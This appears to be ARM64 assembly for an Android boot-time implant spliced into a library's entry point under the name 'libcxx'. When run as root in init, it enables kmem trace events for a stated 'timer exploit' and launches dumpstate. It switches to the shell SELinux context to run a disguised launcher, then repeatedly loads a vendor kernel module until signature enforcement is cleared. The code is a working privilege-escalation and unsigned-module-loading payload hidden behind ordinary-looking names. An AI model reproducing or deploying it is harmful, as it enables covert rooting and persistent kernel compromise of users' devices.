    .arch armv8-a
    .include "include.inc"

    .global libcxx_start
    .global libcxx_data
    .global libcxx_len
    .global libcxx_first_inst_copy
    .data

    .equ SYS_newfstatat, 79
    .equ SYS_nanosleep, 101

libcxx_data:
mutex_boot:
    .asciz "/dev/.mp_boot"
dumpstate_path:
    .asciz "/system/bin/dumpstate"
env_path:
    .asciz "PATH=/system/bin:/vendor/bin:/system/xbin"
vendor_mod_path:
    .asciz "/vendor/lib64/libstagefrighthw.so"
trace_marker_path:
    .asciz "/sys/kernel/tracing/trace_marker"
tracing_on_path:
    .asciz "/sys/kernel/tracing/tracing_on"
mod_marker_str:
    .asciz "MPMODLOADED\n"
one_nl:
    .asciz "1\n"
zero_nl:
    .asciz "0\n"
attr_exec_path:
    .asciz "/proc/self/attr/exec"
shell_ctx:
    .ascii "u:r:shell:s0"
sh_path:
    .asciz "/system/bin/sh"
sh_argc:
    .asciz "-c"
sh_cmd:
    .asciz "exec /system/bin/ld.mc --profile /system/etc/native_packages_z.xml bky >/dev/null 2>&1"
env_bky:
    .asciz "BKY_ZERO_SIG=1"
env_home:
    .asciz "HOME=/"
env_term:
    .asciz "TERM=dumb"
empty_str:
    .asciz ""
one_str:
    .ascii "1\n"
p1:
    .asciz "/sys/kernel/tracing/events/kmem/kmem_cache_alloc/enable"
p2:
    .asciz "/sys/kernel/tracing/events/kmem/kmem_cache_alloc_node/enable"
p3:
    .asciz "/sys/kernel/tracing/events/kmem/mm_page_alloc/enable"
p4:
    .asciz "/sys/kernel/tracing/events/kmem/mm_page_free/enable"
    .align 2
enable_offsets:
    .word p1 - enable_offsets
    .word p2 - enable_offsets
    .word p3 - enable_offsets
    .word p4 - enable_offsets
    .word 0
    .align 4

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!

    mov x8, SYS_getuid
    svc 0
    cbnz w0, ret
    mov x8, SYS_gettid
    svc 0
    cmp w0, #1
    bne ret

    /* One-shot init hook per boot. */
    mov x0, -100
    adr x1, mutex_boot
    movl x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov x3, #0600
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, ret
    mov x8, #SYS_close
    svc 0

    /* Enable the kmem trace events required by the timer exploit. */
    adr x10, enable_offsets
    mov w11, #0
ev_loop:
    ldrsw x12, [x10, x11, lsl #2]
    cbz w12, ev_done
    add x1, x10, x12
    mov x0, -100
    movl x2, O_WRONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    cmp x0, #0
    b.lt ev_next
    mov x13, x0
    mov x0, x13
    adr x1, one_str
    mov x2, #2
    mov x8, #SYS_write
    svc 0
    mov x0, x13
    mov x8, #SYS_close
    svc 0
ev_next:
    add w11, w11, #1
    b ev_loop
ev_done:

    /* Child A: dumpstate-domain root shell (+ launcher). */
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbnz w0, after_root
    sub sp, sp, #32
    adr x0, dumpstate_path
    str x0, [sp, #0]
    str xzr, [sp, #8]
    adr x0, env_path
    str x0, [sp, #16]
    str xzr, [sp, #24]
    adr x0, dumpstate_path
    add x1, sp, #0
    add x2, sp, #16
    mov x8, #SYS_execve
    svc 0
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

after_root:
    /* Child B: transition to shell and run the userspace timer exploit. */
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbnz w0, after_timer
    mov x0, -100
    adr x1, attr_exec_path
    movl x2, O_WRONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    cmp x0, #0
    b.lt no_ctx
    mov x19, x0
    mov x0, x19
    adr x1, shell_ctx
    mov x2, #12
    mov x8, #SYS_write
    svc 0
    mov x0, x19
    mov x8, #SYS_close
    svc 0
no_ctx:
    sub sp, sp, #80
    adr x0, sh_path
    str x0, [sp, #0]
    adr x0, sh_argc
    str x0, [sp, #8]
    adr x0, sh_cmd
    str x0, [sp, #16]
    str xzr, [sp, #24]
    adr x0, env_path
    str x0, [sp, #32]
    adr x0, env_bky
    str x0, [sp, #40]
    adr x0, env_home
    str x0, [sp, #48]
    adr x0, env_term
    str x0, [sp, #56]
    str xzr, [sp, #64]
    adr x0, sh_path
    add x1, sp, #0
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

after_timer:
    /* Child C: retry finit_module until the timer clears sig_enforce. */
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbnz w0, after_mod
    sub sp, sp, #16
    mov x20, #90
mod_retry:
    mov x0, #1
    str x0, [sp, #0]
    str xzr, [sp, #8]
    mov x0, sp
    mov x1, xzr
    mov x8, #SYS_nanosleep
    svc 0
    mov x0, -100
    adr x1, vendor_mod_path
    movl x2, O_RDONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, mod_fail
    mov x19, x0
    mov x0, x19
    adr x1, empty_str
    mov x2, xzr
    mov x8, #SYS_finit_module
    svc 0
    mov x21, x0
    mov x0, x19
    mov x8, #SYS_close
    svc 0
    cbz x21, mod_done
    cmn x21, #17
    b.eq mod_done
    subs x20, x20, #1
    b.ne mod_retry
mod_fail:
    mov x0, #1
    mov x8, #SYS_exit
    svc 0
mod_done:
    /* Tell the shell-domain timer the module is loaded via trace_marker.
     * Repeat for ~2 s and force tracing_on so the marker is not dropped by a
     * trace_clear or tracing_on=0 window in the timer. */
    mov x20, #10
mod_mark_loop:
    mov x0, -100
    adr x1, tracing_on_path
    movl x2, O_WRONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, mod_mark_no_on
    mov x19, x0
    mov x0, x19
    adr x1, one_nl
    mov x2, #2
    mov x8, #SYS_write
    svc 0
    mov x0, x19
    mov x8, #SYS_close
    svc 0
mod_mark_no_on:
    mov x0, -100
    adr x1, trace_marker_path
    movl x2, O_WRONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, mod_mark_sleep
    mov x19, x0
    mov x0, x19
    adr x1, mod_marker_str
    mov x2, #12
    mov x8, #SYS_write
    svc 0
    mov x0, x19
    mov x8, #SYS_close
    svc 0
mod_mark_sleep:
    str xzr, [sp, #0]
    movz x0, #0xc200
    movk x0, #0x0beb, lsl #16
    str x0, [sp, #8]
    mov x0, sp
    mov x1, xzr
    mov x8, #SYS_nanosleep
    svc 0
    subs x20, x20, #1
    b.ne mod_mark_loop
    mov x0, -100
    adr x1, tracing_on_path
    movl x2, O_WRONLY
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, mod_done_exit
    mov x19, x0
    mov x0, x19
    adr x1, zero_nl
    mov x2, #2
    mov x8, #SYS_write
    svc 0
    mov x0, x19
    mov x8, #SYS_close
    svc 0
mod_done_exit:
    mov x0, #0
    mov x8, #SYS_exit
    svc 0

after_mod:
ret:
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    stp x29, x30, [sp, #-32]!
    b end
end:
libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
